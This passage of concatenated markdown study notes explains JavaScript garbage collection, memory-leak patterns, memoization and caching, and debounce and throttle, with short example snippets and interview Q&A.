4. **Use WeakMap for temporary caches**

   ```js
   const cache = new WeakMap();
   function compute(obj) {
     if (cache.has(obj)) return cache.get(obj);
     const r = heavy(obj);
     cache.set(obj, r);
     return r;
   }
   ```

5. **Avoid accumulating data structures**

   * Periodically clear maps, arrays, or LRU caches.
   * Prefer WeakMap/WeakSet for ephemeral associations.

6. **Limit closure scope**

   * Don’t capture huge arrays or DOM elements inside long-lived closures.

---

## **9️⃣ Closures & Memory — the Silent Killer**

```js
function bad() {
  const big = new Array(1e6).fill("x");
  return function() {
    console.log("hi");
  };
}
```

Even though `big` isn’t used, the closure keeps its environment → leak.

✅ **Fix**

```js
function better() {
  let big = new Array(1e6).fill("x");
  big = null;
  return () => console.log("hi");
}
```

Or move heavy data outside closure scope.

---

## **🔟 Weak References in Practice**

### **WeakRef (ES2021+)**

Allows manual weak references when you need to check if an object still exists without preventing GC.

```js
let obj = { data: 1 };
const ref = new WeakRef(obj);

obj = null;
console.log(ref.deref()); // may be undefined after GC
```

**Use only when absolutely necessary** — rarely needed in application code.

---

## **11️⃣ GC Phases in V8 (Simplified Timeline)**

```
New object → allocated in Young Generation
     ↓
Minor GC (Scavenge) collects short-lived objects
     ↓
Survivors promoted to Old Generation
     ↓
Major GC (Mark-Sweep-Compact) cleans unreachable old objects
```

**Heuristic:** many short-lived objects die young (e.g., function locals, temps).

---

## **12️⃣ Micro vs Macro Memory Roots**

**Roots** (always kept):

* `window` / `global`
* Current execution contexts
* Active closures
* Pending async callbacks
* Objects referenced from C++ side (DOM, Web APIs)

---

## **13️⃣ Rapid-Fire Q/A**

| Q                                     | A                                                                |
| ------------------------------------- | ---------------------------------------------------------------- |
| When does GC free memory?             | When object becomes unreachable.                                 |
| Does “out of scope” mean collectible? | No. Only unreachable counts.                                     |
| Do closures block GC?                 | Yes, if they reference variables.                                |
| Are WeakMaps iterable?                | No — keys can disappear anytime.                                 |
| Why does `setInterval` leak?          | Its callback + closure live until cleared.                       |
| Does removing a DOM node free memory? | Only if no JS reference remains.                                 |
| Best cache pattern?                   | WeakMap-based ephemeral cache.                                   |
| How to manually release memory?       | Break references (`obj = null`), clear timers, remove listeners. |
| Are primitives GC’d?                  | Managed automatically; no references → collected.                |

---

## **14️⃣ Interview-Grade Summary**

> “JavaScript GC is reachability-based using Mark-and-Sweep.
> Objects remain in memory as long as they’re reachable from roots.
> Leaks happen through lingering references — global vars, timers, closures, event listeners, caches.
> WeakMap and WeakSet prevent leaks by holding weak keys that don’t block GC.”

---

## **15️⃣ Quick Visual**

```
      [ globalThis ]
             │
      ┌──────┴───────────┐
      ▼                  ▼
 [ reachable obj ]   [ reachable closure ]
      │
      ▼
 [ other objs ]
 (marked ✅)
--------------------------------------
 [ unreachable objs ] → collected 🗑️
```

---

## **16️⃣ Checklist for Leak-Free JS**

✅ Clear timers and intervals
✅ Remove event listeners
✅ Nullify DOM or data references
✅ Use WeakMap/WeakSet for transient caches
✅ Avoid storing large data in closures
✅ Monitor heap snapshots in DevTools
✅ Beware long-lived globals or singletons

---



---

# **How Memory Leaks Happen in JavaScript**

---

## **🔹 First — What’s a Memory Leak?**

A **memory leak** happens when the JS engine **cannot free memory**
because **something still references** an object that’s no longer needed.

* GC only removes **unreachable** objects.
* If you **accidentally keep a reference**, GC will **never touch it**.

So it’s not about “used” or “unused” — it’s about **reachability**.

---

## **1️⃣ Global Variables — The Classic Leak**

If you assign something to `window` or forget `let/const/var`,
you create a **global reference** that never dies.

```js
function leak() {
  leaked = new Array(1e6); // ❌ implicit global variable
}
leak();
```

✅ **Why this leaks:**
`leaked` becomes a property of `window`.
The array stays reachable **forever** → never garbage-collected.

---

## **2️⃣ Forgotten Timers / Intervals**

`setInterval()` keeps its callback **and its entire closure** alive
until it’s cleared.

```js
function start() {
  const big = new Array(1e6).fill('x');
  setInterval(() => console.log(big.length), 1000);
}
start();
```

✅ **Why this leaks:**

* The interval’s closure references `big`.
* The timer runs indefinitely.
* GC sees that the callback is still scheduled → keeps everything alive.

🧹 **Fix:**

```js
clearInterval(id);
```

---

## **3️⃣ Event Listeners Not Removed**

If you remove a DOM node but don’t remove its event listener,
you leak the node **and** the closure captured inside.

```js
const button = document.getElementById("btn");
function onClick() { console.log("clicked"); }

button.addEventListener("click", onClick);
button.remove(); // ❌ still leaks
```

✅ **Why this leaks:**
The element is detached, but the event listener in memory
still references the handler — keeping the node reachable.

🧹 **Fix:**

```js
button.removeEventListener("click", onClick);
```

---

## **4️⃣ Closures Capturing Heavy Data**

Closures remember everything in their outer scope — even if unused.

```js
function outer() {
  const huge = new Array(1e6);
  return () => console.log("hi");
}
const fn = outer();
```

✅ **Why this leaks:**
The inner function (`fn`) keeps the `huge` array alive
because it’s part of the closure’s lexical environment.

🧹 **Fix:**

* Move large variables outside closures.
* Reassign: `huge = null` before returning.

---

## **5️⃣ Detached DOM References**

You remove a node from the DOM but keep a reference in JS.

```js
let div = document.createElement("div");
document.body.appendChild(div);
div.remove(); // visually gone
// ❌ still in memory
```

✅ **Why this leaks:**
`div` is still referenced by the variable `div`.
GC won’t collect it until `div = null`.

🧹 **Fix:**

```js
div.remove();
div = null;
```

---

## **6️⃣ Growing Caches / Maps / Arrays**

You store data dynamically but **never clean it up.**

```js
const cache = new Map();
function remember(user) {
  cache.set(user.id, user); // user objects pile up
}
```

✅ **Why this leaks:**
Each `user` stays referenced inside the Map forever.
GC won’t remove them because the map still holds them.

🧹 **Fix:**
Use `WeakMap` if the keys are objects — entries auto-delete when unreachable.

```js
const safeCache = new WeakMap();
```

---

## **7️⃣ Static Singletons Holding References**

Long-lived singletons (like config or managers)
keep everything they reference alive for the lifetime of the app.

```js
const store = {
  users: [],
  addUser(user) {
    this.users.push(user);
  }
};
```

✅ **Why this leaks:**
If `store` lives forever (like in a SPA),
those `users` will never be freed.

🧹 **Fix:**
Manually clear long-lived containers periodically.

---

## **8️⃣ Missing Cleanup in SPA Navigation**

In single-page apps (React, Vue, Angular, etc.),
components are destroyed logically, but their listeners, timers, or refs can persist.

Example (React-like pattern):

```js
useEffect(() => {
  const id = setInterval(doSomething, 1000);
  return () => clearInterval(id); // ✅ cleanup
}, []);
```

✅ Without cleanup, that timer outlives the component instance → leak.

---

## **9️⃣ Hidden References via Closures in Callbacks**

```js
function register() {
  const heavy = new Array(1e6);
  document.addEventListener("click", () => console.log(heavy.length));
}
register();
```

✅ Even if `heavy` is unused again,
the closure inside the event handler captures it.

🧹 Remove the listener or nullify heavy data before returning.

---

## **🔟 Forgotten Promises / Async Tasks**

If a Promise chain captures references, they live until resolved/rejected.

```js
function leakPromise() {
  const big = new Array(1e6);
  return new Promise(res => setTimeout(() => res(big), 10000));
}
```

✅ **Why this leaks:**
The `big` array stays alive for 10 seconds,
because it’s captured in the unresolved Promise’s closure.

🧹 Cancel or clear long-pending promises when not needed.

---

## **11️⃣ Circular References (JS ↔ DOM or JS ↔ Native)**

Even though JS GC handles circular refs fine,
problems occur when **external (native)** resources are involved.

Example:

```js
const el = document.createElement("div");
el.custom = el; // circular ref
```

✅ DOM nodes have external native references,
making cycles between JS ↔ DOM tricky to collect until both sides are released.

🧹 Break cycles manually (`delete el.custom; el = null;`).

---

## **12️⃣ “Accidental retention” via console or dev tools**

Modern DevTools can hold references to inspected objects.
If you keep objects in the console history (`$0`, `$1`),
they remain alive until you close DevTools or refresh.

---

## **13️⃣ Real-World Example — Slow SPA Leak**

You have a React dashboard with:

* 100+ components
* global store caching data
* event listeners on `window` for resize, scroll, etc.

Over time:

* components unmount
* listeners remain
* store never clears old data
  → Memory grows steadily

GC works fine, but nothing ever becomes unreachable — that’s a **leak**.

---

## **14️⃣ Tools to Detect Memory Leaks**

* **Chrome DevTools → Memory tab**

  * Use “Heap snapshot” to see retained objects.
  * Look for detached DOM nodes or growing closures.

* **Performance tab**

  * Record memory usage over time.
  * If it grows steadily and never drops → leak.

* **Node.js**

  * Use `--inspect` and Chrome DevTools.
  * Or libraries like `heapdump` and `memwatch-next`.

---

## **15️⃣ Quick Rules to Prevent Leaks**

✅ Always clear intervals, timeouts, observers.
✅ Remove event listeners when done.
✅ Nullify references after DOM removal.
✅ Avoid giant objects in closures.
✅ Use `WeakMap`/`WeakSet` for caches.
✅ Monitor heap growth periodically.
✅ Avoid implicit globals.
✅ Break circular JS ↔ DOM references.

---

## **16️⃣ One-Liner Interview Definition**

> “Memory leaks happen when objects remain reachable unintentionally — usually via global variables, unremoved event listeners, timers, or closures that keep references alive. GC can only free unreachable objects, not unused ones.”

---

## **17️⃣ Visualization**

```
[GlobalThis]
    │
    ├── active closures
    │      └── captured objects ❌ (leaked)
    │
    ├── DOM references (detached) ❌
    │
    ├── timers/callbacks ❌
    │
    └── global vars ❌

Everything reachable from here → stays in memory.
```

---


# JavaScript Garbage Collector (GC) Explained in Depth

> Copy this `.md` file as-is. It’s fully detailed — covering memory management, GC algorithms, roots, references, and browser vs Node.js behavior.

---

## 0) TL;DR (Quick Truths)

- JavaScript has **automatic garbage collection** — you don’t manually free memory.
- GC reclaims memory occupied by objects that are **no longer reachable** from the root.
- Reachability, not reference count, determines if an object is collected.
- You can’t force garbage collection directly in browsers.
- GC runs **asynchronously** in background threads, pausing JS execution briefly (called *stop-the-world* pause).
- Modern engines use **generational**, **incremental**, and **concurrent** collectors to reduce pauses.

---

## 1) What Is Garbage Collection?

When JS allocates memory for objects, arrays, closures, etc., that memory stays reserved until the garbage collector frees it.  
GC’s job is to automatically find objects that are **no longer needed** and reclaim their memory.

You don’t free memory manually like in C or C++.

---

## 2) Memory Life Cycle

1. **Allocation** – when a variable or object is created.
2. **Use** – the program reads/writes data.
3. **Release** – memory is freed when data is no longer accessible.

Example:
```js
function example() {
  const user = { name: "Arjun" }; // allocated
  console.log(user.name); // used
} // user is no longer reachable here, memory can be collected

When `example()` finishes, `user` goes out of scope and becomes unreachable.

---

## 3) The Root Concept (Reachability)

Garbage collection works based on **reachability** — not reference count.

> An object is **reachable** if it can be accessed by some path from a root.

### Roots

* Global variables (like `window` in browsers, `global` in Node)
* The currently executing stack (local variables and parameters)
* Active closures
* DOM elements referenced by JS variables

### Reachability graph (simplified)

```
Root
 ├──> window
 ├──> current call stack
 └──> objects referenced by them
      └──> further nested objects...
```

When no references from any root can reach an object, it’s garbage.

---

## 4) Example: Reachability

```js
let obj = {
  name: "Arjun",
  details: { city: "Delhi" },
};

let ref = obj.details;
obj = null;
```

Here:

* `obj` was pointing to the object.
* `ref` still points to `obj.details`, so that nested object remains reachable.
* The outer object becomes unreachable and will be garbage collected.

---

## 5) Reference vs Reachability

| Case                                    | Reference Count | Reachable? | Collected? |
| --------------------------------------- | --------------- | ---------- | ---------- |
| Still referenced from root              | >0              | ✅ Yes      | ❌ No       |
| No references from root                 | 0               | ❌ No       | ✅ Yes      |
| Circular references but no path to root | >0              | ❌ No       | ✅ Yes      |

GC is not fooled by circular references — it tracks reachability, not counts.

---

## 6) Circular Reference Example

```js
function makeCycle() {
  const a = {};
  const b = {};
  a.ref = b;
  b.ref = a;
  return "done";
}
makeCycle();
```

Even though `a` and `b` reference each other, they are **unreachable** after the function ends — GC collects both.

---

## 7) JS Engine Memory Model

Memory is divided into regions:

| Area             | Stores                                         |
| ---------------- | ---------------------------------------------- |
| **Stack**        | Primitives, local variables, function contexts |
| **Heap**         | Objects, arrays, closures                      |
| **Code segment** | Function code                                  |

Garbage collection targets the **heap**.

---

## 8) GC Algorithms (Used in V8, SpiderMonkey, etc.)

### 8.1 Mark-and-Sweep (Base Algorithm)

1. **Mark** – start from roots, mark all reachable objects.
2. **Sweep** – free everything unmarked.

```mermaid
flowchart TD
  A[Roots] --> B[Mark reachable objects]
  B --> C[Sweep unmarked objects]
  C --> D[Free memory]
```

Simplified idea:

```js
// pseudo-behavior
let reachable = findAllReachableFromRoot();
heap.forEach(obj => {
  if (!reachable.has(obj)) free(obj);
});
```

---

### 8.2 Generational GC

Objects are divided into two generations:

* **Young generation** – newly created, short-lived objects.
* **Old generation** – long-lived objects that survived multiple cycles.

Why?
Most objects die young. GC can clean the young generation frequently and cheaply.

**Young-space collectors:** *Scavenge, Minor GC*
**Old-space collectors:** *Mark-Sweep + Mark-Compact (Major GC)*

---

### 8.3 Incremental & Concurrent GC

To avoid blocking the main thread:

* **Incremental GC**: splits work into smaller chunks.
* **Concurrent GC**: does marking in parallel with JS execution.
* **Compacting GC**: moves live objects to reduce fragmentation.

V8 (Chrome, Node.js) uses a mix of:

* *Minor GC (Scavenge)* for short-lived.
* *Major GC (Mark-Sweep / Mark-Compact)* for long-lived.
* *Concurrent marking & sweeping* to reduce pauses.

---

## 9) Weak References and Memory Leaks

### Strong vs Weak References

* **Strong reference:** prevents object from being collected.
* **Weak reference:** doesn’t prevent GC.

```js
let weak = new WeakMap();
let obj = {};
weak.set(obj, "data");
obj = null; // Object eligible for GC, entry removed automatically
```

**WeakMap** and **WeakSet** allow keys to be garbage collected when no longer referenced elsewhere.

---

## 10) Memory Leaks in JS

Even with GC, memory leaks happen when you keep unnecessary references alive.

### Common Causes

| Cause                             | Example                                | Fix                                  |
| --------------------------------- | -------------------------------------- | ------------------------------------ |
| **Accidental global vars**        | `x = 10;`                              | Use `"use strict"`                   |
| **Lingering event listeners**     | `element.addEventListener` not removed | `removeEventListener` when done      |
| **Closures retaining references** | Unused outer variables                 | Nullify or limit scope               |
| **Caches**                        | Large objects stored forever           | Implement cache eviction             |
| **Detached DOM elements**         | DOM nodes kept in JS vars              | Set `var = null` when removing nodes |

---

## 11) Browser vs Node.js GC

| Aspect        | Browser (V8, SpiderMonkey) | Node.js (V8)                                              |
| ------------- | -------------------------- | --------------------------------------------------------- |
| Control       | No manual trigger          | You can use `--expose-gc` and `global.gc()` for debugging |
| Monitoring    | Chrome DevTools Memory tab | `node --inspect` and `--trace-gc`                         |
| GC Type       | Generational + Incremental | Same (V8)                                                 |
| Visualization | Heap snapshots             | `v8.getHeapStatistics()`                                  |

---

## 12) DevTools — Memory Inspection

### Chrome DevTools → Memory tab

* **Take Heap Snapshot** – see retained objects and references.
* **Allocation Timeline** – track growth.
* **Garbage Collect (trash icon)** – manually trigger GC in debugging mode.

### Useful for:

* Detecting leaks.
* Understanding object lifetimes.
* Checking closures holding memory.

---

## 13) JS Objects Lifecycle Example

```js
function app() {
  let user = { name: "A" }; // allocated
  let data = { ref: user }; // allocated
  user = null;              // still reachable via data
  data = null;              // now both unreachable -> GC later
}
```

GC doesn’t run instantly after `data = null`. It runs *when the engine decides memory pressure requires it.*

---

## 14) Performance Notes

* **GC pauses** can freeze the UI briefly.
* Minimize object churn inside animations.
* Avoid creating large temporary objects in tight loops.
* Reuse objects where possible (object pooling).

---

## 15) Summary Table

| Concept             | Description                                         |
| ------------------- | --------------------------------------------------- |
| **Automatic GC**    | JS frees memory automatically based on reachability |
| **Mark-and-Sweep**  | Standard algorithm: mark live → sweep dead          |
| **Generational GC** | Separate young & old spaces for efficiency          |
| **WeakMap/WeakSet** | Don’t prevent GC, good for ephemeral associations   |
| **Memory Leak**     | Object still reachable accidentally                 |
| **Stop-the-world**  | GC temporarily halts JS execution                   |
| **Heap snapshot**   | Tool to visualize memory usage                      |
| **Incremental GC**  | Breaks GC into small steps to avoid long pauses     |

---

## 16) Quick Interview Answers

**Q:** How does JS GC work?
**A:** It’s automatic. The collector tracks reachability from roots and frees unreachable objects.

**Q:** What is the mark-and-sweep algorithm?
**A:** It marks reachable objects from roots and sweeps away the unmarked ones.

**Q:** Does JS use reference counting?
**A:** No, modern engines use reachability; circular references don’t matter.

**Q:** What is a memory leak in JS?
**A:** When an object remains reachable but unnecessary, preventing GC from reclaiming it.

**Q:** What are WeakMaps used for?
**A:** To store data keyed by objects without preventing their collection.

**Q:** Can you manually run GC?
**A:** Not in browsers; in Node, only with `--expose-gc` flag for diagnostics.

**Q:** Why use generational GC?
**A:** Most objects die young — collecting young space frequently is efficient.

**Q:** What’s stop-the-world?
**A:** The engine pauses JS while GC runs.

---

## 17) Visual Summary (ASCII)

```
       Roots
        │
        ▼
   ┌──────────────┐
   │ Reachable Obj│◄─── GC keeps
   └──────────────┘
        │
        │   Unreachable
        ▼
   ┌──────────────┐
   │  Garbage     │───► Collected
   └──────────────┘
```

---

## 18) Final Takeaways

* JS GC is **automatic**, but not magic — leaks still happen if references persist.
* Always **remove event listeners** and **nullify references** to heavy objects.
* GC is optimized, incremental, and concurrent — you don’t control when it runs.
* Use **DevTools memory snapshots** to audit real leaks.
* **Reachability is key** — if nothing can reach it, it’s gone.

---



```
```
# **JavaScript Performance Optimization: Memoization & Caching**

---

## **1. Core Definition**

### **Memoization**

Memoization is an optimization technique where the result of a function call is **stored (cached)**, so the same inputs don’t trigger recomputation.
If the function is called again with identical arguments, the stored result is returned instantly.

> **Key idea:** Avoid re-doing expensive calculations by remembering past results.

### **Caching**

Caching is a **broader concept** — it stores data or responses (not just function results) to improve speed and efficiency.
It can occur at multiple levels:

* **Memory cache (in RAM)**
* **Browser cache (HTTP, Service Worker)**
* **Database cache (Redis, Memcached)**

> Memoization is a *subset* of caching applied to **functions**.

---

## **2. Difference Between Memoization and Caching**

| Feature         | Memoization                        | Caching                                       |
| --------------- | ---------------------------------- | --------------------------------------------- |
| **Scope**       | Function-specific                  | System/application-wide                       |
| **Storage**     | In-memory JS object (usually)      | Filesystem, database, CDN, etc.               |
| **Use case**    | Avoid recomputation of same inputs | Reduce latency by reusing expensive resources |
| **Example**     | Fibonacci sequence optimization    | Browser stores CSS/JS/images                  |
| **Granularity** | Fine (per function)                | Coarse (per resource or response)             |

---

## **3. Why It Matters**

### **Performance Boost**

Avoids redundant execution of expensive operations:

* Recursive calculations (Fibonacci, factorial)
* API calls with same params
* Computed values in React rendering

### **Time Complexity**

Without memoization: **Exponential**
With memoization: **Linear**

---

## **4. Memoization in JavaScript**

### **Basic Example**

```js
function memoize(fn) {
  const cache = {};
  return function(...args) {
    const key = JSON.stringify(args);
    if (cache[key]) return cache[key];
    const result = fn(...args);
    cache[key] = result;
    return result;
  };
}

function slowSquare(n) {
  for (let i = 0; i < 1e8; i++); // simulate heavy work
  return n * n;
}

const fastSquare = memoize(slowSquare);

console.time('first');
console.log(fastSquare(5)); // computed
console.timeEnd('first');

console.time('second');
console.log(fastSquare(5)); // from cache
console.timeEnd('second');
```

### **Output**

```
first: 500ms (approx)
second: 0ms (cached)
```

---

## **5. Internal Flow**

1. Function is called with arguments
2. Arguments are converted to a unique key (`JSON.stringify(args)` or Map)
3. Check if key exists in cache
4. If yes → return stored result
5. If no → compute, store, and return

---

## **6. Best Practice: Using `Map` Instead of Object**

```js
function memoize(fn) {
  const cache = new Map();
  return function(...args) {
    const key = args.toString();
    if (cache.has(key)) return cache.get(key);
    const result = fn(...args);
    cache.set(key, result);
    return result;
  };
}
```

`Map` maintains insertion order and allows any type as key.

---

## **7. React Memoization (Practical)**

### **`useMemo`**

Caches **computed values** between renders.

```jsx
const value = useMemo(() => computeExpensiveValue(a, b), [a, b]);
```

### **`useCallback`**

Caches **function references** to prevent unnecessary re-renders.

```jsx
const handleClick = useCallback(() => doSomething(id), [id]);
```

### **`React.memo`**

Prevents re-rendering of a component if props haven’t changed.

```jsx
const MyComponent = React.memo(({ value }) => <div>{value}</div>);
```

---

## **8. Real-World Example: API Caching**

```js
const apiCache = new Map();

async function fetchData(url) {
  if (apiCache.has(url)) return apiCache.get(url);

  const res = await fetch(url);
  const data = await res.json();
  apiCache.set(url, data);
  return data;
}

fetchData('/api/users'); // network call
fetchData('/api/users'); // cached
```

---

## **9. Browser-Level Caching**

| Type                       | Layer      | Example                            |
| -------------------------- | ---------- | ---------------------------------- |
| **HTTP Cache**             | Browser    | `Cache-Control`, `ETag`, `Expires` |
| **Service Worker Cache**   | PWA        | `caches.open('v1')`                |
| **Memory Cache**           | JS runtime | Objects, variables                 |
| **IndexedDB/LocalStorage** | Persistent | Store offline data                 |

---

## **10. Cache Invalidation (The Hardest Part)**

**Problem:** When data changes, the cache becomes stale.

**Solutions:**

* **Time-based (TTL):** Expire after a fixed duration.
* **Event-based:** Invalidate when data changes.
* **Version-based:** Change cache key with version tag.

```js
function memoizeWithExpiry(fn, ttl = 5000) {
  const cache = new Map();
  return function(...args) {
    const key = args.toString();
    const now = Date.now();
    if (cache.has(key)) {
      const { value, time } = cache.get(key);
      if (now - time < ttl) return value;
    }
    const result = fn(...args);
    cache.set(key, { value: result, time: now });
    return result;
  };
}
```

---

## **11. When Not to Use Memoization**

* Function output changes frequently
* Memory is limited (large cache size)
* Low-cost computations
* Inputs are highly dynamic (few cache hits)

---

## **12. Performance Comparison (Example: Fibonacci)**

| Input | Without Memoization | With Memoization |
| ----- | ------------------- | ---------------- |
| 30    | ~300ms              | ~1ms             |
| 35    | ~1500ms             | ~1ms             |
| 40    | ~9000ms             | ~1ms             |

---

## **13. Time & Space Complexity**

| Aspect               | Without Memoization | With Memoization  |
| -------------------- | ------------------- | ----------------- |
| **Time Complexity**  | Exponential (O(2ⁿ)) | Linear (O(n))     |
| **Space Complexity** | O(1)                | O(n) due to cache |

---

## **14. Rapid Fire Interview Questions**

### **Basic**

1. What is memoization?
2. How is memoization different from caching?
3. Why is memoization useful?
4. Where is memoization stored in JS?
5. Is memoization pure or impure?

### **Intermediate**

6. How can you implement memoization manually?
7. Why use `Map` over object for caching?
8. What is cache invalidation?
9. Can you memoize async functions?
10. What is the difference between `useMemo` and `useCallback`?

### **Advanced**

11. How does React.memo use shallow comparison internally?
12. What are pitfalls of JSON.stringify in cache key creation?
13. How to memoize functions with complex object arguments?
14. What’s the impact of memoization on memory footprint?
15. What’s the TTL and how to implement it?

---

## **15. Common Pitfalls & Gotchas**

| Issue                      | Description                                                          |
| -------------------------- | -------------------------------------------------------------------- |
| **Over-memoization**       | Caching trivial computations adds memory cost                        |
| **Reference-based inputs** | Objects/arrays with same values but different references won’t match |
| **Memory leaks**           | Cache not cleared or TTL not managed                                 |
| **Async data**             | Promises must be cached carefully                                    |
| **Serialization**          | `JSON.stringify` can reorder keys → inconsistent keys                |

---

## **16. Optimized Async Memoization Example**

```js
function asyncMemoize(fn) {
  const cache = new Map();
  return async function(...args) {
    const key = JSON.stringify(args);
    if (cache.has(key)) return cache.get(key);
    const promise = fn(...args);
    cache.set(key, promise);
    return promise;
  };
}
```

---

## **17. Real Use Cases**

* Fibonacci / Factorial recursion
* Expensive math operations
* Debounced API requests
* Repeated DOM queries
* GraphQL query results
* Search filters with identical inputs
* Data visualization calculations

---

## **18. Comparison Table: Memoization vs Other Optimizations**

| Technique        | Purpose                | Persistent | Level          |
| ---------------- | ---------------------- | ---------- | -------------- |
| **Memoization**  | Cache function outputs | No         | Code level     |
| **Debounce**     | Delay execution        | No         | Function level |
| **Throttle**     | Limit rate of calls    | No         | Function level |
| **Lazy Loading** | Load only when needed  | No         | Resource level |
| **HTTP Caching** | Cache web responses    | Yes        | Network level  |

---

## **19. Internal Memory Model (Diagram)**

```
+-----------------------+
| Function call: f(5)   |
+-----------------------+
           |
           v
   Cache Lookup (key=5)
      |         |
  [Hit]      [Miss]
    |           |
Return value   Compute result
                |
                v
          Store in Cache
```

---

## **20. Final Concept Recap**

| Concept         | Meaning                   | Example                         |
| --------------- | ------------------------- | ------------------------------- |
| **Memoization** | Function-level caching    | `useMemo`, custom memoize       |
| **Caching**     | System-wide storage reuse | `HTTP`, `LocalStorage`, `Redis` |
| **Goal**        | Speed & Efficiency        | Less recomputation              |
| **Tradeoff**    | Time vs Space             | Faster runtime, more memory     |

---
# ⚙️ **Debounce & Throttle — The Real Fundamentals (JS Performance Mastery)**

These two are the **most asked frontend interview topics** — especially for React, event handling, and performance optimization.

They both control **how often a function executes**, but their timing logic differs.
Let’s go from real-world intuition → internal mechanics → deep technical breakdown → interview traps.

---

## 🧠 1. The Problem They Solve

Some events fire **too frequently**, like:

* `scroll`
* `mousemove`
* `resize`
* `keypress`
* `input`

If you attach a function directly, it’ll run **hundreds of times per second** — killing performance.

Example:

```js
window.addEventListener('scroll', () => console.log('Scroll'))
```

⬆️ Logs **non-stop**, not usable for analytics, API calls, or UI updates.

---

# 🔹 2. What is Debounce?

---

## ⚙️ Definition

**Debounce** ensures a function executes **only after a certain period of inactivity**.

If the function keeps being called, the timer resets.

👉 In plain English:

> “Wait until the user stops triggering the event.”

---

### Example: Typing Search Input

```js
function searchHandler() {
  console.log('Searching...')
}
const debouncedSearch = debounce(searchHandler, 500)
input.addEventListener('input', debouncedSearch)
```

✅ The search runs **only when the user stops typing for 500ms**.

---

## ⚙️ Core Concept (Step-by-Step)

1. You call the debounced function.
2. Timer starts.
3. If called again before the delay ends → previous timer cancels.
4. Only after inactivity for the delay duration → actual call happens.

---

## ⚙️ Debounce Implementation

```js
function debounce(fn, delay) {
  let timer
  return function(...args) {
    clearTimeout(timer)
    timer = setTimeout(() => fn.apply(this, args), delay)
  }
}
```

✅ Uses `setTimeout()`
✅ Cancels previous pending execution via `clearTimeout()`
✅ Keeps `this` and arguments context using `apply()`

---

## ⚙️ Behavior Timeline

```
Event:    |----|----|----|-----------|----|
Calls:    1    2    3               4
Timer: resets resets resets   executes after 3 idle ticks
```

---

## ⚙️ Real Use Cases

| Use Case                   | Why Debounce                          |
| -------------------------- | ------------------------------------- |
| Live search (API on input) | Wait until user stops typing          |
| Window resize event        | Recalculate layout after resize stops |
| Form validation            | Validate after user finishes typing   |
| Autocomplete suggestions   | Prevent overloading API               |

---

## ⚙️ Leading vs Trailing Debounce

You can control **when** the function executes:

* **Leading edge** → immediately on first call.
* **Trailing edge** → after inactivity (default).

### Example (Enhanced Debounce)

```js
function debounce(fn, delay, immediate = false) {
  let timer
  return function(...args) {
    const callNow = immediate && !timer
    clearTimeout(timer)
    timer = setTimeout(() => {
      timer = null
      if (!immediate) fn.apply(this, args)
    }, delay)
    if (callNow) fn.apply(this, args)
  }
}
```

---

# 🔸 3. What is Throttle?

---

## ⚙️ Definition

**Throttle** ensures a function executes at **regular intervals**,
**ignoring extra calls** during that time.

👉 In plain English:

> “Run at most once every X milliseconds, no matter how many times it’s triggered.”

---

### Example: Scroll Position Logger

```js
function logScroll() {
  console.log('Scroll:', window.scrollY)
}
window.addEventListener('scroll', throttle(logScroll, 1000))
```

✅ Logs **at most once per second**, no matter how fast you scroll.

---

## ⚙️ Core Concept (Step-by-Step)

1. On first trigger → execute immediately.
2. Ignore further calls until delay period passes.
3. Once time window ends → next call allowed.

---

## ⚙️ Throttle Implementation (Timestamp)

```js
function throttle(fn, limit) {
  let lastCall = 0
  return function(...args) {
    const now = Date.now()
    if (now - lastCall >= limit) {
      lastCall = now
      fn.apply(this, args)
    }
  }
}
```

✅ Uses `Date.now()` to check time difference.
✅ Simple and efficient.

---

## ⚙️ Behavior Timeline

```
Event:   |----|----|----|----|----|----|----|
Calls:   1    2    3    4    5    6    7
Exec:    1               4               7
```

---

## ⚙️ Real Use Cases

| Use Case       | Why Throttle                         |
| -------------- | ------------------------------------ |
| Scroll event   | Update scroll position periodically  |
| Resize event   | Prevent frequent layout calculations |
| Button clicks  | Prevent double submission            |
| Mouse movement | Limit UI redraw or animation         |

---

# 🧩 4. Debounce vs Throttle — Core Difference

| Feature       | Debounce                         | Throttle                        |
| ------------- | -------------------------------- | ------------------------------- |
| Timing        | Runs after user stops triggering | Runs periodically               |
| Control       | Waits for silence                | Ignores extra calls             |
| Typical Delay | 300–500ms                        | 100–200ms                       |
| Real Use      | Search bar, resize end           | Scroll tracking, API rate limit |
| Mechanism     | `setTimeout()` reset             | Timer or timestamp window       |
| Behavior      | Only last call matters           | Executes at intervals           |
| Analogy       | “Wait until calm”                | “Run every X sec”               |

---

# ⚙️ 5. Throttle (Timer-Based Alternative)

You can throttle using a timer instead of timestamps.

```js
function throttle(fn, delay) {
  let shouldWait = false
  return function(...args) {
    if (shouldWait) return
    fn.apply(this, args)
    shouldWait = true
    setTimeout(() => shouldWait = false, delay)
  }
}
```

✅ Easier logic for beginners
✅ Still prevents over-calling
❌ Can delay slightly depending on interval alignment

---

# 🔩 6. Visual Comparison

```
Debounce (delay=500ms)
  ──────────────┐
Trigger:  | | | |         |        |
Execute:             •              •

Throttle (limit=500ms)
  ──────────────┐
Trigger:  | | | |         |        |
Execute:  •     •          •        •
```

---

# ⚙️ 7. Combining with Event Listeners

### Debounce Example

```js
window.addEventListener('resize', debounce(() => {
  console.log('Resized (final)')
}, 400))
```

### Throttle Example

```js
window.addEventListener('scroll', throttle(() => {
  console.log('Scroll update')
}, 500))
```

---

# 🧱 8. Memory & `this` Context Considerations

* Always use `.apply(this, args)` or arrow functions to preserve context.
* Don’t create new debounced/throttled function each render (e.g., in React).
* Keep one stable reference.

✅ React Example:

```jsx
const handleScroll = useMemo(() => throttle(onScroll, 500), [onScroll])
useEffect(() => {
  window.addEventListener('scroll', handleScroll)
  return () => window.removeEventListener('scroll', handleScroll)
}, [handleScroll])
```

---

# ⚔️ 9. Edge Cases

### (a) Debounce Delay Reset

```js
fn() → wait 300ms → fn() again resets → no call yet
```

### (b) Throttle Ignores Extra Calls

```js
fn() → next call before 300ms ignored → executes after cooldown
```

### (c) Leading/Trailing Config in Throttle

```js
function throttle(fn, delay, { leading = true, trailing = true } = {}) {
  let lastCall = 0
  let timeout
  return function(...args) {
    const now = Date.now()
    const remaining = delay - (now - lastCall)
    if (remaining <= 0 && leading) {
      clearTimeout(timeout)
      lastCall = now
      fn.apply(this, args)
    } else if (trailing && !timeout) {
      timeout = setTimeout(() => {
        lastCall = Date.now()
        timeout = null
        fn.apply(this, args)
      }, remaining)
    }
  }
}
```

✅ Control over **when** to fire — first call, last call, or both.

---

# ⚙️ 10. Real-World Analogy

| Scenario          | Technique | Behavior                      |
| ----------------- | --------- | ----------------------------- |
